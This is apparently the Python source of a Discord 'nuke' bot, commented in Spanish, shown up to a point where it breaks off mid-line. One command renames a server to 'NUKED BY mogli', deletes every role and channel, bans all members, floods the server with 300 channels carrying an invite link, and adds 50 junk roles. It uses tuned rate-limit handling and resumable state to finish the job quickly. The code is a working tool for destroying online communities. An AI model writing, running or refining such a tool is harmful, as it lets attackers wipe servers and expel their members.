import os
import sys
import json
import time
import signal
import asyncio
import logging
import random

import discord
from discord.ext import commands
from aiohttp import web
from logging.handlers import RotatingFileHandler

# ============================== CONFIG ==============================
PREFIX = os.getenv("PREFIX", "!")

NOMBRE_SERVIDOR = "NUKED BY mogli"
NOMBRE_CANAL_BASE = "esqueleto"
CANTIDAD_CANALES = 300
LINK = "https://discord.gg/h43rxZ5HM"

NOMBRES_ROLES = [f"role-{i}" for i in range(1, 51)]
CANTIDAD_ROLES = 50

MOTIVO = "Nuke"
BORRAR_MENSAJES_SEGUNDOS = 0
CONFIRMAR = True

RITMO_BORRAR_CANAL = 8.0
RITMO_CREAR_CANAL = 2.0
RITMO_MENSAJE = 10.0
RITMO_BORRAR_ROL = 4.0
RITMO_CREAR_ROL = 2.0

MAX_CREAR_CANAL = 3.5
MAX_MENSAJE = 12.0

CONCURRENCIA_BORRADO = 12
CONCURRENCIA_CREACION = 8
CONCURRENCIA_MENSAJE = 10

MAX_CANALES_DISCORD = 500
MARGEN_CANALES = 20

TIMEOUT_PETICION = 30
TIMEOUT_NUKE = 90 * 60
MAX_REANUDACIONES = 20

ESTADO_PATH = os.getenv("ESTADO_PATH", "nuke_estado.json")
LOG_PATH = os.getenv("LOG_PATH", "nuke.log")

FASES = ["renombrar", "roles", "baneos", "borrar", "crear", "links", "roles_nuevos", "fin"]
# ====================================================================

log = logging.getLogger("nuke")
log.setLevel(logging.INFO)

_consola = logging.StreamHandler(sys.stdout)
_consola.setFormatter(logging.Formatter("%(asctime)s %(levelname)s: %(message)s"))
log.addHandler(_consola)

try:
    _archivo = RotatingFileHandler(LOG_PATH, maxBytes=2_000_000, backupCount=3, encoding="utf-8")
    _archivo.setFormatter(logging.Formatter("%(asctime)s %(levelname)s %(name)s: %(message)s"))
    log.addHandler(_archivo)
except OSError:
    pass

TOKEN = os.getenv("NUKE_TOKEN") or os.getenv("DISCORD_TOKEN")

intents = discord.Intents.default()
intents.members = True
intents.message_content = True
intents.guilds = True

bot = commands.Bot(
    command_prefix=PREFIX,
    intents=intents,
    help_command=None,
    max_ratelimit_timeout=300,
)

NUKE_EN_CURSO = False
TAREA_NUKE = None
ESTADO = None
_LOCK_ESTADO = asyncio.Lock()


# ---------------------------------------------------------------- estado

def cargar_estado():
    try:
        with open(ESTADO_PATH, "r", encoding="utf-8") as f:
            return json.load(f)
    except (OSError, ValueError):
        return None


def _escribir(datos):
    tmp = ESTADO_PATH + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(datos, f, ensure_ascii=False)
    os.replace(tmp, ESTADO_PATH)


async def guardar():
    if ESTADO is None:
        return
    async with _LOCK_ESTADO:
        _escribir(ESTADO)


async def borrar_estado():
    global ESTADO
    ESTADO = None
    async with _LOCK_ESTADO:
        try:
            os.remove(ESTADO_PATH)
        except OSError:
            pass


def toca(fase_actual, fase):
    try:
        return FASES.index(fase_actual) <= FASES.index(fase)
    except ValueError:
        return True


# ---------------------------------------------------------------- ritmo

class Ritmo:
    def __init__(self, por_segundo, maximo, minimo=0.4):
        self.por_segundo = por_segundo
        self.maximo = maximo
        self.minimo = minimo
        self._lock = asyncio.Lock()
        self._ultimo = 0.0
        self._exitos = 0

    @property
    def intervalo(self):
        return 1.0 / self.por_segundo

    async def esperar(self):
        async with self._lock:
            ahora = asyncio.get_running_loop().time()
            falta = self._ultimo + self.intervalo - ahora
            if falta > 0:
                await asyncio.sleep(falta)
            self._ultimo = asyncio.get_running_loop().time()

    async def pausar(self, segundos):
        async with self._lock:
            objetivo = asyncio.get_running_loop().time() + segundos
            if objetivo > self._ultimo:
                self._ultimo = objetivo

    async def castigo(self):
        async with self._lock:
            self.por_segundo = max(self.minimo, self.por_segundo * 0.6)
            self._exitos = 0

    async def premio(self):
        async with self._lock:
            self._exitos += 1
            if self._exitos >= 15 and self.por_segundo < self.maximo:
                self.por_segundo = min(self.maximo, self.por_segundo * 1.15)
                self._exitos = 0


RITMOS = []


def nuevo_ritmo(base, maximo, minimo=0.4):
    r = Ritmo(base, maximo, minimo)
    RITMOS.append(r)
    return r


RITMO_BORRAR = nuevo_ritmo(RITMO_BORRAR_CANAL, 12.0)
RITMO_CREAR = nuevo_ritmo(RITMO_CREAR_CANAL, MAX_CREAR_CANAL, minimo=0.3)
RITMO_MSG = nuevo_ritmo(RITMO_MENSAJE, MAX_MENSAJE)
RITMO_BORRAR_ROL = nuevo_ritmo(RITMO_BORRAR_ROL, 8.0)
RITMO_ROL = nuevo_ritmo(RITMO_CREAR_ROL, 4.0)


async def castigo_global(segundos):
    """429 global: frena todos los ritmos a la vez."""
    for r in RITMOS:
        await r.pausar(segundos)


async def con_reintentos(factory, ritmo=None, intentos=5, intentos_429=80):
    fallos = 0
    esperas = 0
    while True:
        try:
            r = await asyncio.wait_for(factory(), timeout=TIMEOUT_PETICION)
            if ritmo:
                await ritmo.premio()
            return r
        except discord.HTTPException as e:
            if e.status == 429:
                esperas += 1
                if esperas > intentos_429:
                    log.error("429 x%d, abandono", esperas)
                    return None
                espera = float(getattr(e, "retry_after", 0) or 0)
                espera = max(espera, 1.0)
                log.warning("429, pausa global %.1fs (intento %d)", espera, esperas)
                if ritmo:
                    await ritmo.castigo()
                await castigo_global(espera)
                continue
            fallos += 1
            log.warning("HTTP %s: %s", e.status, getattr(e, "text", ""))
            if fallos >= intentos:
                return None
            await asyncio.sleep(1 + fallos)
        except (asyncio.TimeoutError, OSError):
            fallos += 1
            log.warning("timeout/red, reintento %d", fallos)
            if fallos >= intentos:
                return None
            await asyncio.sleep(1 + fallos)


async def pool(items, factory, workers):
    cola = asyncio.Queue()
    for x in items:
        cola.put_nowait(x)

    async def worker():
        while True:
            if ESTADO and ESTADO.get("cancelado"):
                return
            try:
                x = cola.get_nowait()
            except asyncio.QueueEmpty:
                return
            try:
                await factory(x)
            except asyncio.CancelledError:
                raise
            except Exception:
                log.exception("worker")

    await asyncio.gather(*(worker() for _ in range(workers)))


async def monitor(rep, estado, total, etiqueta, inicio):
    while True:
        await asyncio.sleep(8)
        hecho = estado["hecho"]
        seg = max(time.time() - inicio, 1)
        v = hecho / seg
        eta = int((total - hecho) / v) if v > 0 else 0
        await rep.update(
            f"{etiqueta} · {hecho}/{total} · {v:.1f}/s · ETA {eta}s · "
            f"ritmo {RITMO_CREAR.por_segundo:.1f}/s"
        )
        if hecho >= total:
            return


class Reporte:
    def __init__(self, autor, canal):
        self.autor = autor
        self.canal = canal
        self.dm = None
        self.canal_msg = None
        self._lock = asyncio.Lock()

    async def iniciar(self, texto):
        try:
            self.dm = await self.autor.send(texto)
        except discord.HTTPException:
            self.dm = None
            if self.canal:
                try:
                    self.canal_msg = await self.canal.send(texto)
                except discord.HTTPException:
                    self.canal_msg = None

    async def update(self, texto):
        async with self._lock:
            for msg in (self.dm, self.canal_msg):
                if not msg:
                    continue
                try:
                    await msg.edit(content=texto)
                except discord.HTTPException:
                    pass


# ---------------------------------------------------------------- fases

async def fase_renombrar(guild, rep, e):
    await rep.update("1/6 · Renombrando servidor...")

    async def _op():
        await guild.edit(name=NOMBRE_SERVIDOR, reason=MOTIVO)
        return True

    if not await con_reintentos(_op):
        await rep.update("1/6 · No pude renombrar, sigo.")
    e["fase"] = "roles"
    await guardar()


async def fase_roles(guild, rep, e):
    await rep.update("2/6 · Borrando roles...")
    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    saltados = len(guild.roles) - len(roles)
    hechos = 0

    async def borrar(r):
        nonlocal hechos
        async def _op():
            await r.delete(reason=MOTIVO)
            return True
        await RITMO_BORRAR_ROL.esperar()
        if await con_reintentos(_op, RITMO_BORRAR_ROL):
            hechos += 1

    await pool(roles, borrar, CONCURRENCIA_BORRADO)
    e["roles_borrados"] = e.get("roles_borrados", 0) + hechos
    e["fase"] = "baneos"
    await guardar()
    await rep.update(f"2/6 · Roles borrados: {hechos} (saltados {saltados})")


async def fase_baneos(guild, rep, e, yo, autor):
    await rep.update("3/6 · Baneando miembros...")
    excluir = {yo.id, autor.id, guild.owner_id}
    ids = [m.id for m in guild.members if m.id not in excluir]
    baneados = 0
    fallidos = 0

    for i in range(0, len(ids), 100):
        if e.get("cancelado"):
            break
        crudos = ids[i:i + 100]
        chunk = [discord.Object(id=uid) for uid in crudos]
        try:
            await asyncio.wait_for(
                guild.bulk_ban(
                    chunk, reason=MOTIVO, delete_message_seconds=BORRAR_MENSAJES_SEGUNDOS
                ),
                timeout=TIMEOUT_PETICION,
            )
            baneados += len(chunk)
        except Exception:
            for uid in crudos:
                async def _op(uid=uid):
                    await guild.ban(
                        discord.Object(id=uid),
                        reason=MOTIVO,
                        delete_message_seconds=BORRAR_MENSAJES_SEGUNDOS,
                    )
                    return True
                if await con_reintentos(_op):
                    baneados += 1
                else:
                    fallidos += 1
        await rep.update(f"3/6 · Baneados: {baneados}/{len(ids)} (fallidos {fallidos})")

    e["baneados"] = e.get("baneados", 0) + baneados
    e["fallidos"] = e.get("fallidos", 0) + fallidos
    e["fase"] = "borrar"
    await guardar()


async def fase_borrar(guild, rep, e):
    await rep.update("4/6 · Borrando canales...")
    canales = sorted(guild.channels, key=lambda c: isinstance(c, discord.CategoryChannel))
    hechos = 0

    async def borrar(c):
        nonlocal hechos
        async def _op():
            await c.delete(reason=MOTIVO)
            return True
        await RITMO_BORRAR.esperar()
        if await con_reintentos(_op, RITMO_BORRAR):
            hechos += 1

    await pool(canales, borrar, CONCURRENCIA_BORRADO)

    vueltas = 0
    while len(guild.channels) > MAX_CANALES_DISCORD - MARGEN_CANALES and vueltas < 4:
        vueltas += 1
        await rep.update(f"4/6 · Limpieza extra {vueltas}/4 ({len(guild.channels)} canales)...")
        for c in sorted(guild.channels, key=lambda c: isinstance(c, discord.CategoryChannel)):
            async def _op(c=c):
                await c.delete(reason=MOTIVO)
                return True
            await RITMO_BORRAR.esperar()
            await con_reintentos(_op, RITMO_BORRAR)

    restantes = len(guild.channels)
    if restantes > MAX_CANALES_DISCORD - MARGEN_CANALES:
        raise RuntimeError(f"quedan {restantes} canales, no caben {CANTIDAD_CANALES}")

    e["canales_borrados"] = e.get("canales_borrados", 0) + hechos
    e["fase"] = "crear"
    await guardar()
    await rep.update(f"4/6 · Canales borrados: {hechos}")


async def fase_crear(guild, rep, e, inicio):
    await rep.update("5/6 · Creando canales...")

    existentes = {c.name for c in guild.channels}
    hechos = e.get("creados", [])
    pendientes = [
        i for i in range(1, CANTIDAD_CANALES + 1)
        if f"{NOMBRE_CANAL_BASE}-{i:04d}" not in existentes
    ]

    if hechos:
        await rep.update(f"5/6 · Reanudando: {len(hechos)} ya creados, faltan {len(pendientes)}")

    estado = {"hecho": 0}
    total = len(pendientes)
    contador = 0

    async def crear(i):
        nonlocal contador
        nombre = f"{NOMBRE_CANAL_BASE}-{i:04d}"

        async def _op():
            return await guild.create_text_channel(nombre, reason=MOTIVO)

        await RITMO_CREAR.esperar()
        canal = await con_reintentos(_op, RITMO_CREAR)
        if canal is None:
            return
        e["creados"].append(nombre)
        estado["hecho"] += 1
        contador += 1
        if contador % 10 == 0:
            await guardar()

    mon = asyncio.create_task(monitor(rep, estado, total, "5/6 · Canales", inicio))
    try:
        await pool(pendientes, crear, CONCURRENCIA_CREACION)
    finally:
        mon.cancel()

    e["fase"] = "links"
    await guardar()
    await rep.update(f"5/6 · Canales creados: {len(e['creados'])}")


async def fase_links(guild, rep, e, inicio):
    await rep.update("6/6 · Mandando el link...")

    por_nombre = {c.name: c for c in guild.channels}
    hechos = set(e.get("links", []))
    objetivos = [
        por_nombre[n] for n in e["creados"]
        if n in por_nombre and n not in hechos
    ]

    estado = {"hecho": 0}
    total = len(objetivos)
    contador = 0

    async def mandar(canal):
        nonlocal contador
        async def _op():
            await canal.send(LINK)
            return True
        await RITMO_MSG.esperar()
        if await con_reintentos(_op, RITMO_MSG):
            e["links"].append(canal.name)
            contador += 1
            if contador % 25 == 0:
                await guardar()
        estado["hecho"] += 1

    mon = asyncio.create_task(monitor(rep, estado, total, "6/6 · Links", inicio))
    try:
        await pool(objetivos, mandar, CONCURRENCIA_MENSAJE)
    finally:
        mon.cancel()

    e["fase"] = "roles_nuevos"
    await guardar()
    await rep.update(f"6/6 · Links enviados: {len(e.get('links', []))}")


async def fase_roles_nuevos(guild, rep, e):
    await rep.update("6/6 · Creando roles...")
    hechos = 0

    async def crear_rol(nombre):
        nonlocal hechos
        async def _op():
            await guild.create_role(
                name=nombre[:100], colour=discord.Colour.random(), reason=MOTIVO
            )
            return True
        await RITMO_ROL.esperar()
        if await con_reintentos(_op, RITMO_ROL):
            hechos += 1

    nombres = [NOMBRES_ROLES[i % len(NOMBRES_ROLES)] for i in range(CANTIDAD_ROLES)]
    await pool(nombres, crear_rol, 4)
    e["roles_creados"] = hechos
    e["fase"] = "fin"
    await guardar()


# ---------------------------------------------------------------- ejecución

async def ejecutar(guild, autor, canal):
    global ESTADO
    e = ESTADO
    inicio = e["inicio"]

    rep = Reporte(autor, canal)
    await rep.iniciar("💥 Nuke en marcha, te reporto por aquí.")

    yo = guild.me

    if toca(e["fase"], "renombrar"):
        await fase_renombrar(guild, rep, e)
    if toca(e["fase"], "roles"):
        await fase_roles(guild, rep, e)
    if toca(e["fase"], "baneos"):
        await fase_baneos(guild, rep, e, yo, autor)
    if toca(e["fase"], "borrar"):
        await fase_borrar(guild, rep, e)
    if toca(e["fase"], "crear"):
        await fase_crear(guild, rep, e, inicio)
    if toca(e["fase"], "links"):
        await fase_links(guild, rep, e, inicio)
    if toca(e["fase"], "roles_nuevos"):
        await fase_roles_nuevos(guild, rep, e)

    dur = int(time.time() - inicio)
    cancelado = " (cancelado)" if e.get("cancelado") else ""
    await rep.update(
        f"✅ **Nuke terminado{cancelado}**\n"
        f"Roles: {e.get('roles_borrados', 0)} borrados / {e.get('roles_creados', 0)} creados\n"
        f"Miembros: {e.get('baneados', 0)} baneados, {e.get('fallidos', 0)} fallidos\n"
        f"Canales: {e.get('canales_borrados', 0)} borrados / {len(e['creados'])} creados "
        f"({len(e.get('links', []))} con link)\n"
        f"Duración: {dur}s\n"
        f"Server: `{guild.name}`"
    )
    log.info("nuke terminado en %ss", dur)
    await borrar_estado()


async def supervisar(guild, autor, canal):
    global TAREA_NUKE, NUKE_EN_CURSO
    try:
        await asyncio.wait_for(ejecutar(guild, autor, canal), timeout=TIMEOUT_NUKE)
    except asyncio.TimeoutError:
        log.error("timeout global")
        if ESTADO:
            ESTADO["fase"] = ESTADO["fase"]
            await guardar()
        await _avisar(autor, canal, "❌ Nuke detenido por tiempo. Usa `!reanudar` para seguir.")
    except asyncio.CancelledError:
        await guardar()
        raise
    except Exception as ex:
        log.exception("fallo en nuke")
        await guardar()
        await _avisar(autor, canal, f"❌ Nuke interrumpido: `{ex!r}`. Usa `!reanudar`.")
    finally:
        NUKE_EN_CURSO = False
        TAREA_NUKE = None


async def _avisar(autor, canal, texto):
    try:
        await autor.send(texto)
        return
    except discord.HTTPException:
        pass
    if canal:
        try:
            await canal.send(texto)
        except discord.HTTPException:
            pass


# ---------------------------------------------------------------- comandos

@bot.command(name="nuke", aliases=["boom"])
@commands.guild_only()
@commands.has_permissions(administrator=True)
@commands.bot_has_permissions(administrator=True)
async def nuke(ctx):
    global NUKE_EN_CURSO, TAREA_NUKE, ESTADO

    if NUKE_EN_CURSO:
        return await ctx.send("Ya hay un nuke en curso. `!estado` / `!cancelar`.")

    previo = cargar_estado()
    if previo:
        return await ctx.send(
            "Hay un nuke a medias guardado. Usa `!reanudar` para continuarlo "
            "o `!cancelar` para descartarlo."
        )

    guild = ctx.guild
    if CONFIRMAR:
        await ctx.send(
            f"💥 **NUKE en `{guild.name}`**\n"
            f"Se borra TODO (roles y canales), se banean ~{guild.member_count} miembros "
            f"y se crean {CANTIDAD_CANALES} canales + {CANTIDAD_ROLES} roles.\n"
            f"Escribe `si` en 20s."
        )

        def check(m):
            return (
                m.author == ctx.author
                and m.channel == ctx.channel
                and m.content.strip().lower() in ("si", "sí")
            )

        try:
            await bot.wait_for("message", check=check, timeout=20)
        except asyncio.TimeoutError:
            return await ctx.send("Cancelado.")

    ESTADO = {
        "guild_id": guild.id,
        "autor_id": ctx.author.id,
        "canal_id": ctx.channel.id,
        "fase": "renombrar",
        "creados": [],
        "links": [],
        "inicio": time.time(),
        "cancelado": False,
        "reanudaciones": 0,
    }
    await guardar()

    NUKE_EN_CURSO = True
    TAREA_NUKE = asyncio.create_task(supervisar(guild, ctx.author, ctx.channel))
    await ctx.send("Arrancado.")


@bot.command(name="reanudar")
@commands.guild_only()
@commands.has_permissions(administrator=True)
async def reanudar(ctx):
    global NUKE_EN_CURSO, TAREA_NUKE, ESTADO

    if NUKE_EN_CURSO:
        return await ctx.send("Ya hay algo en curso.")

    datos = cargar_estado()
    if not datos:
        return await ctx.send("No hay nada guardado que reanudar.")

    if datos.get("reanudaciones", 0) >= MAX_REANUDACIONES:
        return await ctx.send(f"Demasiadas reanudaciones ({MAX_REANUDACIONES}). Usa `!cancelar`.")

    guild = bot.get_guild(datos["guild_id"]) or ctx.guild
    if not guild:
        return await ctx.send("No encuentro ese 

                              
